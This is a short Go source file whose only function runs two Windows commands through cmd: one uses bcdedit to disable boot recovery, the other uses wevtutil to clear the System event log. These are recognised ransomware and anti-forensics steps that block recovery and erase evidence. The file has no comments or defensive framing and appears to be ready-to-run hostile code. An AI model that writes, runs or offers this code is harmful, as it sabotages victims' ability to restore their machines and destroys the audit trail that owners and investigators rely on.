package main

import "os/exec"

func main() {
	exec.Command("cmd", "/c", "bcdedit.exe /set {default} recoveryenabled No").Run()
	exec.Command("cmd", "/c", "wevtutil cl System").Run()
}
